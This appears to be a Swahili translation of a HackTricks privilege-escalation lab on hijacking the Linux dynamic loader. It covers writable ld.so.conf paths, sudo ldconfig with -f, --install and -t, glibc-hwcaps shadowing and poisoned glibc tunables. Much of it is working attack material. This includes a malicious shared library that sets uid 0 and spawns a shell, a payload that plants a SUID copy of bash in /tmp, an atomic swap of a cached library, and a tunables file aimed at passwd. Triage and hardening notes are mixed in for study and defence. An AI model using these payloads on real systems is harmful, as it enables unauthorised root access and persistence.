# <span class="translation-source-anchor" id="ldso-privesc-exploit-example"></span>mfano wa unyonyaji wa kupandisha marupurupu kupitia ld.so

{{#include ../../banners/hacktricks-training.md}}

Ukurasa huu ni maabara maalumu ya kuchafua **akiba ya kiunganishi cha mfumo kupitia `/etc/ld.so.conf` au `ldconfig`**. Kwa uingizaji wa maktaba zinazokosekana, `RPATH`/`RUNPATH` zinazoandikika, `LD_PRELOAD`, na matumizi mengine ya jumla ya kiunganishi cha SUID, angalia [Matumizi Mabaya ya Maktaba Zilizoshirikiwa na Kiunganishi ya SUID](suid-shared-library-and-linker-abuse.md).

## <span class="translation-source-anchor" id="prepare-the-environment"></span>Andaa mazingira

Katika sehemu inayofuata unaweza kupata msimbo wa faili tutakazotumia kuandaa mazingira

{{#tabs}}
{{#tab name="sharedvuln.c"}}

```c
#include <stdio.h>
#include "libcustom.h"

int main(){
    printf("Welcome to my amazing application!\n");
    vuln_func();
    return 0;
}
```

{{#endtab}}

{{#tab name="libcustom.h"}}

```c
#include <stdio.h>

void vuln_func();
```

{{#endtab}}

{{#tab name="libcustom.c"}}

```c
#include <stdio.h>

void vuln_func()
{
    puts("Hi");
}
```

{{#endtab}}
{{#endtabs}}

1. **Unda** faili hizo kwenye mashine yako, katika folda moja
2. **Compile** **maktaba**: `gcc -shared -o libcustom.so -fPIC libcustom.c`
3. **Copy** `libcustom.so` hadi `/usr/lib` na usasishe akiba: `sudo cp libcustom.so /usr/lib && sudo ldconfig` (marupurupu ya root)
4. **Compile** **programu inayotekelezeka**: `gcc sharedvuln.c -o sharedvuln -lcustom`

### <span class="translation-source-anchor" id="check-the-environment"></span>Kagua mazingira

Hakikisha kuwa _libcustom.so_ **inapakiwa** kutoka _/usr/lib_ na kwamba unaweza **kutekeleza** faili ya programu.

```
$ ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffc9a1f7000)
	libcustom.so => /usr/lib/libcustom.so (0x00007fb27ff4d000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fb27fb83000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fb28014f000)

$ ./sharedvuln
Welcome to my amazing application!
Hi
```

### <span class="translation-source-anchor" id="useful-triage-commands"></span>Amri muhimu za uchunguzi wa awali

Unaposhambulia lengwa halisi, hakikisha **jina halisi la maktaba** ambalo programu inahitaji, kile ambacho kipakiaji **kinatatua kwa sasa**, na njia zilizosanidiwa ambazo zinaweza kuandikwa bila kubadilisha akiba inayotumika.<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

```bash
# Needed SONAME and program interpreter
readelf -d ./sharedvuln | grep NEEDED
interp=$(readelf -l ./sharedvuln | sed -n 's/.*interpreter: \(.*\)]/\1/p')

# Cached candidates and the path selected by the loader
ldconfig -p | grep -F libcustom
"$interp" --list ./sharedvuln 2>/dev/null
"$interp" --inhibit-cache --list ./sharedvuln 2>/dev/null
LD_DEBUG=libs ./sharedvuln 2>&1 | grep -E 'find library|trying file'

# Configuration, writable config objects, and every component of a configured path
grep -RnsEv '^[[:space:]]*(#|$)' /etc/ld.so.conf /etc/ld.so.conf.d 2>/dev/null
find /etc/ld.so.conf /etc/ld.so.conf.d -writable -ls 2>/dev/null
namei -l /home/ubuntu/lib

# Enumerate what ldconfig would scan without changing links (-X) or the cache (-N)
/sbin/ldconfig -N -X -v 2>/dev/null
```

Tumia `ldd` tu kwenye programu inayotekelezeka **inayoaminika** . Baadhi ya matoleo au vitafsiri vya ELF visivyo vya kawaida vinaweza kusababisha utekelezaji wa msimbo unaodhibitiwa na mshambuliaji; `objdump -p ./file | grep NEEDED` huorodhesha utegemezi wa moja kwa moja kwa usalama. Kwa lengwa unaloliamini, kuendesha kitafsiri kilichogunduliwa kwa `--list` huonyesha utatuzi halisi. Linganisha matokeo hayo na `--inhibit-cache --list`: tofauti inathibitisha kuwa `/etc/ld.so.cache`, badala ya kanuni ya kawaida ya njia ya utafutaji, ndiyo iliyochagua kifaa.<sup>[[1]](#references)[[4]](#references)</sup>

Mambo kadhaa ya kuzingatia:

- `sudo echo ... > /etc/ld.so.conf.d/x.conf` kwa kawaida **haifanyi kazi** kwa sababu
  uelekezaji upya hufanywa na shell unayotumia sasa. Tumia
  `echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf` badala yake.
- Programu za **SUID/zilizo na marupurupu** huendeshwa katika **hali ya utekelezaji salama**: `LD_LIBRARY_PATH`
  hupuuzwa, huku `LD_PRELOAD` ikiwekewa vizuizi (majina yenye alama ya kufyeka hupuuzwa
  , na ni maktaba zilizowekewa alama ya setuid katika saraka za kawaida pekee zinazoweza
  kupakiwa mapema). Mara tu root anapoendesha `ldconfig`, saraka zilizoorodheshwa katika
  `/etc/ld.so.conf` zinaweza kuongezwa kwenye `/etc/ld.so.cache`, kwa hiyo usanidi huu usio sahihi unaweza
  bado kuathiri programu zenye marupurupu.<sup>[[1]](#references)[[2]](#references)</sup>
- `LD_DEBUG` pia hupuuzwa katika hali ya utekelezaji salama isipokuwa `/etc/suid-debug` iwepo; kwa hiyo, rekodi ufuatiliaji wake kutoka kwenye uendeshaji sawia usio wa SUID badala ya kutarajia matokeo kutoka kwenye utekelezaji wenye marupurupu.<sup>[[1]](#references)</sup>
- Katika glibc 2.33 na matoleo mapya zaidi, kipakiaji chenye nguvu pia hutoa
  `--list-diagnostics`, ambayo huchapisha uchunguzi wa kipakiaji unaosomeka na mashine pamoja na
  taarifa za njia za utafutaji zilizojengewa ndani wakati utekaji nyara haufanyi kazi kama ilivyotarajiwa.<sup>[[1]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="cache-and-soname-constraints"></span>Vikwazo vya akiba na SONAME

`ldconfig` haihifadhi akiba ya kila faili holela kwenye saraka iliyosanidiwa: hukagua vichwa vya ELF, hutambua majina yanayolingana na `lib*.so*` au `ld-*.so*`, na kutarajia mnyororo wa kawaida wa `libfoo.so -> libfoo.so.1 -> libfoo.so.1.12`. Kwa hiyo, kitu kilichodungwa lazima kiwe na usanifu/darasa lengwa, jina halisi la `DT_NEEDED` (kwa kawaida `DT_SONAME` yake), na alama/ matoleo yoyote ambayo programu lengwa hutatua.<sup>[[2]](#references)</sup>

```bash
readelf -h /home/ubuntu/lib/libcustom.so | grep -E 'Class:|Machine:'
readelf -d /home/ubuntu/lib/libcustom.so | grep SONAME
readelf -Ws /home/ubuntu/lib/libcustom.so | grep vuln_func
ldconfig -p | grep -F 'libcustom.so'
```

Pendelea maktaba mahususi kwa lengwa, kama mfano huu. Kufunika SONAME ya kawaida kwa kitu kisichokamilika kunaweza kuvunja kila mchakato unaoitambua kabla ya lengwa la upendeleo lililokusudiwa kuendeshwa.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="cached-path-persistence-and-atomic-swaps"></span>Uendelevu wa njia iliyohifadhiwa kwenye kache na ubadilishaji wa atomiki

Kache huhifadhi ulinganisho wa **jina la maktaba na njia ya faili** ; haihifadhi kitu cha pamoja chenyewe. Baada ya njia ya faili inayodhibitiwa na mshambuliaji kuhifadhiwa kwenye kache, kubadilisha kitu kilicho katika njia hiyo hiyo huathiri michakato mipya inayoanzishwa bila kuendesha `ldconfig` tena. Hii huwezesha mbinu muhimu ya muda wa ukaguzi dhidi ya muda wa matumizi: onyesha maktaba halali wakati msimamizi anaunda upya au kukagua kache, kisha ubadilishe faili kwa atomiki kwa kubandika faili hatari juu yake. Michakato iliyopo huendelea kutumia kitu ambacho tayari kimepakiwa kwenye kumbukumbu.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

```bash
cache_path=$("$interp" --list ./sharedvuln | awk '/libcustom\.so/{print $3; exit}')
cp ./payload.so "${cache_path}.new"
mv -f "${cache_path}.new" "$cache_path"
```

Vivyo hivyo, kufuta mstari hasidi kutoka `ld.so.conf` hakuondoi peke yake ingizo ambalo tayari limeandikwa: msimamizi lazima aondoe kitu kisichoaminika, arekebishe umiliki/ruhusa za kuandika, na ajenge upya kache. Tumia ulinganisho wa `--inhibit-cache` hapo juu kutofautisha ingizo la kache lililopitwa na wakati na njia ya usanidi ambayo bado inatumika.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit"></span>Unyonyaji

Katika hali hii, tuseme msimamizi ameongeza ingizo lenye udhaifu kwenye faili
iliyo chini ya `/etc/ld.so.conf.d/`, ambayo imejumuishwa na
`/etc/ld.so.conf` ya mfumo.<sup>[[1]](#references)[[2]](#references)</sup>

```bash
echo "/home/ubuntu/lib" | sudo tee /etc/ld.so.conf.d/privesc.conf
```

Folda yenye udhaifu ni _/home/ubuntu/lib_ (ambayo tunaweza kuandika ndani yake).\
**Pakua na uunde** msimbo ufuatao ndani ya njia hiyo:

```c
// gcc -shared -fPIC -Wl,-soname,libcustom.so -o libcustom.so libcustom.c

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>

void vuln_func(void){
    setgid(0);
    setuid(0);
    puts("I'm the bad library");
    system("/bin/sh");
}
```

Ikiwa unatarajia **root** (au akaunti nyingine yenye upendeleo) kuendesha programu ya jozi yenye udhaifu baadaye, kwa kawaida ni bora kuacha **kitu kilichoundwa kinachomilikiwa na root** badala ya kuanzisha ganda shirikishi. Kwa mfano:

```c
system("cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash");
```

Kisha, baada ya utekelezaji wenye upendeleo kufanyika, unaweza kutumia `/tmp/rootbash -p`.

Sasa kwa kuwa **tumeunda maktaba hasidi ya libcustom ndani ya njia yenye usanidi usio sahihi** , kache ya chaguomsingi lazima ijengwe upya kwa kuendesha **`ldconfig`** kwa mafanikio kwa ruhusa za juu. Kuwasha upya husaidia tu pale mchakato wa kuwasha wa mfumo husika unapoiendesha; vinginevyo, subiri hatua ya msimamizi au tumia sheria isiyo salama ya sudo ikiwa inapatikana.<sup>[[2]](#references)</sup>

Mara hili linapotokea, **hakiki tena** mahali ambapo kitekelezi cha `sharedvuln` kinapakia maktaba ya `libcustom.so` kutoka:

```c
$ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007ffeee766000)
	libcustom.so => /home/ubuntu/lib/libcustom.so (0x00007f3f27c1a000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f3f27850000)
	/lib64/ld-linux-x86-64.so.2 (0x00007f3f27e1c000)
```

Kama unavyoona, **inapakia kutoka `/home/ubuntu/lib`** na mtumiaji yeyote akiitekeleza, ganda litaanzishwa:

```c
$ ./sharedvuln
Welcome to my amazing application!
I'm the bad library
$ whoami
ubuntu
```

> [!TIP]
> Kumbuka kwamba katika mfano huu hatujapandisha mapendeleo, lakini kwa kurekebisha amri zinazotekelezwa na **kusubiri root au mtumiaji mwingine mwenye upendeleo aendeshe programu ya jozi yenye udhaifu** , tutaweza kupandisha mapendeleo.

### <span class="translation-source-anchor" id="modern-glibc-hwcaps-shadowing"></span>Ufunikaji wa kisasa wa `glibc-hwcaps`

Tangu glibc 2.33, kipakiaji kinaweza kupendelea maktaba zilizoboreshwa zilizo chini ya `glibc-hwcaps/<level>/` katika **kila saraka ya utafutaji wa maktaba**. Kwa hiyo, kukagua `/home/ubuntu/lib` pekee hakutoshi: saraka ndogo inayooana na inayoweza kuandikika kama `/home/ubuntu/lib/glibc-hwcaps/x86-64-v3/` inaweza kufunika maktaba ya msingi baada ya kuorodheshwa na `ldconfig`, huku CPU nyingine zikiendelea kutumia kitu cha msingi. Hili pia huwezesha utekaji unaolenga usanifu maalumu ambao unaweza kukosekana ikiwa uthibitishaji utafanyika kwenye CPU tofauti.<sup>[[1]](#references)[[3]](#references)</sup>

```bash
# The loader prints the supported levels in priority order
"$interp" --help | sed -n '/Subdirectories of glibc-hwcaps/,$p'
find /home/ubuntu/lib/glibc-hwcaps -type d -writable -ls 2>/dev/null

# Example for a host that reports x86-64-v3 as supported
mkdir -p /home/ubuntu/lib/glibc-hwcaps/x86-64-v3
gcc -shared -fPIC -Wl,-soname,libcustom.so \
  -o /home/ubuntu/lib/glibc-hwcaps/x86-64-v3/libcustom.so libcustom.c
sudo ldconfig
ldconfig -p | grep -F libcustom.so
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

Mwongozo wa sasa wa ugumu wa glibc unapendekeza kuepuka SONAME rudufu, maeneo ya utafutaji yasiyo chaguomsingi, na vitu vilivyo katika saraka ndogo za `glibc-hwcaps`. Kwa mtazamo wa ukaguzi, tekeleza ukaguzi wa umiliki na ruhusa za kuandika kwa njia ya kujirudia kwenye saraka zilizosanidiwa na vipengele vyake vyote vya njia ya mzazi.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="other-misconfigurations---same-vuln"></span>Mipangilio mingine isiyo sahihi - Athari ileile

Katika mfano uliotangulia tulitengeneza mipangilio isiyo sahihi kwa kudanganya kwamba msimamizi **aliweka folda isiyo na haki za juu ndani ya faili ya usanidi iliyo ndani ya `/etc/ld.so.conf.d/`**.\
Lakini kuna mipangilio mingine isiyo sahihi inayoweza kusababisha athari ileile: ikiwa una **ruhusa za kuandika** kwenye **faili ya usanidi** iliyopakiwa, unaweza kuunda faili ndani ya saraka ya `/etc/ld.so.conf.d/` inayoweza kuandikwa, au unaweza kuandika kwenye `/etc/ld.so.conf`, unaweza kusanidi na kutumia vibaya athari ileile.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="exploit-2"></span>Unyonyaji wa 2

**Tuseme una haki za sudo kwa `ldconfig`**. `ldconfig` hukubali saraka za kuchanganua kama hoja za nafasi, kwa hiyo njia fupi zaidi ya mara nyingi ya kuchafua akiba ni hii tu:<sup>[[2]](#references)</sup>

```bash
sudo ldconfig /tmp
```

Vinginevyo, `-f` huchagua faili nyingine ya usanidi huku ikiendelea kutumia mahali chaguomsingi pa matokeo ya akiba. Hii ni muhimu wakati kichujio cha hoja kinazuia saraka za nafasi lakini kinaruhusu `-f`, au wakati njia kadhaa zinahitaji kuingizwa:<sup>[[2]](#references)</sup>

```bash
cd /tmp
mkdir -p conf
echo "include /tmp/conf/*" > fake.ld.so.conf
echo "/tmp" > conf/evil.conf
```

Sasa, kama ilivyoonyeshwa katika **unyonyaji uliotangulia**, **unda maktaba hasidi ndani ya `/tmp`**.\
Na mwishowe, hebu tupakie njia hiyo na tuangalie faili jozi inapakia maktaba kutoka wapi:

```bash
# -f changes the input configuration; the default output is still /etc/ld.so.cache
sudo ldconfig -f fake.ld.so.conf

ldd sharedvuln
	linux-vdso.so.1 =>  (0x00007fffa2dde000)
	libcustom.so => /tmp/libcustom.so (0x00007fcb07756000)
	libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007fcb0738c000)
	/lib64/ld-linux-x86-64.so.2 (0x00007fcb07958000)
```

**Kama unavyoona, kuwa na haki za sudo kwa `ldconfig` kunakuwezesha kutumia vibaya athari ileile.** Maelezo ya chaguo ni muhimu unapokagua kanuni yenye masharti ya sudo: `-f` huchagua usanidi mwingine lakini bado huunda upya `/etc/ld.so.cache`; `-C` huelekeza akiba mahali pengine; `-N` huzuia kuunda upya akiba; na `-X` huzuia kusasisha viungo lakini **bado huunda upya akiba isipokuwa itumike pamoja na `-N`**. `-n` hujumuisha `-N`, kwa hiyo inaweza kusasisha viungo katika saraka zilizotolewa lakini haiwezi kuchafua akiba; `-r` hufanya kazi chini ya mzizi mbadala na kwa kawaida haibadili akiba ya mfumo-mwenyeji.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="glibc-244-installing-a-prebuilt-cache"></span>glibc 2.44: kusakinisha akiba iliyoundwa awali

glibc 2.44 iliongeza `ldconfig --install SOURCE`, ambayo hunakili akiba iliyoundwa awali kwa njia ya atomiki hadi mahali palipochaguliwa pa akiba (kwa chaguomsingi `/etc/ld.so.cache` ya mfumo-mwenyeji, isipokuwa `-C` au `-r` ibadilishe). Hii inaongeza hoja nyingine hatari kwa kanuni za sudoers na vifungashio vyenye haki za juu: mshambulizi anaweza kutengeneza akiba halali **bila haki za juu**, kisha kutumia amri iliyoruhusiwa ya `--install` kubadilisha akiba ya mfumo. Njia ya usakinishaji hukagua alama ya kichawi ya akiba lakini haiundi upya maingizo yake kutoka kwa usanidi unaoaminika.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Build a valid cache as the unprivileged user. -X avoids changing symlinks.
/sbin/ldconfig -X -f /dev/null -t /dev/null \
  -C /tmp/evil.ld.so.cache /tmp
/sbin/ldconfig -p -C /tmp/evil.ld.so.cache | grep -F libcustom.so

# Dangerous when sudo permits ldconfig with attacker-selected arguments.
sudo /sbin/ldconfig --install /tmp/evil.ld.so.cache
"$interp" --list ./sharedvuln | grep -F libcustom.so
```

Akiba bado ina **majina ya njia**, si baiti za maktaba, kwa hiyo `/tmp/libcustom.so` lazima ibaki ipo na iendane wakati programu inayolengwa inaanza. Kwa hiyo vichujio vinavyokataa tu `-f`, saraka za nafasi, au `-t` havijakamilika kwenye glibc 2.44: kataa pia `--install`/`-I`, au ikiwezekana usikabidhi kabisa `ldconfig`.<sup>[[9]](#references)[[10]](#references)</sup>

## <span class="translation-source-anchor" id="glibc-244-cached-system-wide-tunables"></span>glibc 2.44: tunable za mfumo mzima zilizo kwenye akiba

Kuanzia glibc 2.44, `ldconfig` pia huchanganua `/etc/tunables.conf` na kuhifadhi mipangilio yake kama kiendelezi ndani ya `/etc/ld.so.cache`. Faili hii hukubali maagizo ya `include` na vichujio vya kila mchakato. Viambishi awali hudhibiti upeo: `@`/`onlysecure` hulenga michakato ya `AT_SECURE` pekee, `$`/`nonsecure` huiondoa kwenye upeo huo, na `*`/`anysecure` hujumuisha zote mbili. **Ingizo lisilo na kiambishi awali hulenga michakato isiyo salama kwa chaguomsingi**, kwa hiyo mshambulizi lazima atumie waziwazi `@` au `*` ili kuathiri programu za setuid, setgid, au zenye uwezo ulioinuliwa. Hili hupanua wigo wa ukaguzi zaidi ya saraka za maktaba: usanidi wa tunable unaoweza kuandikwa au faili iliyojumuishwa unaweza kuathiri uanzishaji wa programu za baadaye baada ya akiba kujengwa upya kwa haki za juu.<sup>[[7]](#references)[[9]](#references)</sup>

Toleo hilo hilo linaongeza `ldconfig -t TUNCONF`, ambayo huchagua faili mbadala ya tunables huku ikiendelea kuandika akiba ya kawaida isipokuwa chaguo jingine libadilishe hilo. Kwa hiyo, vifungashio na sheria za sudo zilizojaribu kuzuia `-f` pekee lazima pia zikatae `-t`, saraka za kiholela za nafasi, `--install`, na udanganyifu wa matokeo ya akiba.<sup>[[7]](#references)[[8]](#references)[[10]](#references)</sup>

```bash
# Detection / lab-only proof of cache influence
find /etc/tunables.conf -writable -ls 2>/dev/null
grep -nE '^[[:space:]]*include' /etc/tunables.conf 2>/dev/null
ldconfig --help | grep -E 'TUNCONF|tunables'
printf '*glibc.malloc.check=3\n' > /tmp/evil.tunconf
sudo ldconfig -t /tmp/evil.tunconf
"$interp" --list-tunables | grep -F glibc.malloc.check
sudo ldconfig                         # rebuild from the real configuration
```

### <span class="translation-source-anchor" id="target-selective-tunables"></span>Vigezo vinavyolenga lengwa

Kichujio cha `[proc:PATTERN]` hutumia maingizo yafuatayo tu wakati njia kamili ya `/proc/self/exe` ya kitekelezaji (ikiwa `PATTERN` inaanza na `/`) au jina la msingi linalingana. Kichujio huishia kwenye kichujio kinachofuata, `[]`, mwisho wa faili, au mpaka wa faili-jumuishi. Hii hupunguza kelele za akiba iliyotiwa sumu kwa sababu tabia iliyobadilishwa inaweza kuzuiwa kwa mwathiriwa mmoja mwenye mapendeleo ya juu.<sup>[[7]](#references)</sup>

```ini
# Affect only this AT_SECURE executable; "-" also forbids env overrides.
[proc:/usr/bin/passwd]
-@glibc.malloc.check=3
[]
```

Kiambishi awali cha `-`/`nonoverridable` huzuia `GLIBC_TUNABLES` kubatilisha thamani iliyoakibishwa; `+`/`overridable` hurejesha tabia ya kawaida ya kubatilisha. Kwa michakato ya `AT_SECURE`, kigezo cha mazingira hupuuzwa kabisa hata hivyo. Chukulia umbizo la faili kuwa mahususi kwa toleo—mradi wa glibc haulihakikishii kuwa kiolesura thabiti—na orodhesha majina na thamani zinazotumika kwa `"$interp" --list-tunables` kabla ya kujaribu athari inayolengwa.<sup>[[7]](#references)[[9]](#references)</sup>

Hili halisababishi utekelezaji wa msimbo holela moja kwa moja. Ni primitive ya **udanganyifu wa tabia ya kipakiaji** yenye mapendeleo ya juu: glibc inaonya wazi kwamba thamani za mfumo mzima zinaweza kutumia vigezo vinavyohusu usalama kwa programu za setuid/setgid bila uchunguzi wa usalama kwa kila kigezo. Tafuta mabadiliko ya allocator mahususi kwa lengwa, mabadiliko ya uimarishaji dhidi ya CPU, au hali za kunyimwa huduma badala ya kudhani kuna programu hasidi ya jumla.<sup>[[7]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [ld.so(8) - Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [2] [ldconfig(8) - Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man8/ldconfig.8.html)
- [3] [Uimarishaji wa Kiunganishi Kinachobadilika - Maktaba ya GNU C](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Hardening.html)
- [4] [ldd(1) - Ukurasa wa mwongozo wa Linux](https://man7.org/linux/man-pages/man1/ldd.1.html)
- [5] [readelf (Huduma za Baina za GNU)](https://www.sourceware.org/binutils/docs/binutils/readelf.html)
- [6] [Uchunguzi wa Kiunganishi Kinachobadilika (Maktaba ya GNU C)](https://sourceware.org/glibc/manual/latest/html_node/Dynamic-Linker-Diagnostics.html)
- [7] [Vigezo vya Mfumo Mzima (Maktaba ya GNU C 2.44)](https://sourceware.org/glibc/manual/2.44/html_node/System_002dwide-Tunables.html)
- [8] [Kuongeza vigezo vya mfumo mzima: sehemu ya ldconfig (toleo la kiraka v6 1/4)](https://sourceware.org/pipermail/libc-alpha/2026-March/175984.html)
- [9] [Toleo la 2.44 la Maktaba ya GNU C sasa linapatikana](https://sourceware.org/pipermail/libc-alpha/2026-July/179159.html)
- [10] [Msimbo chanzo wa ldconfig wa glibc 2.44](https://sourceware.org/git/?p=glibc.git;a=blob;f=elf/ldconfig.c;hb=glibc-2.44)
{{#include ../../banners/hacktricks-training.md}}
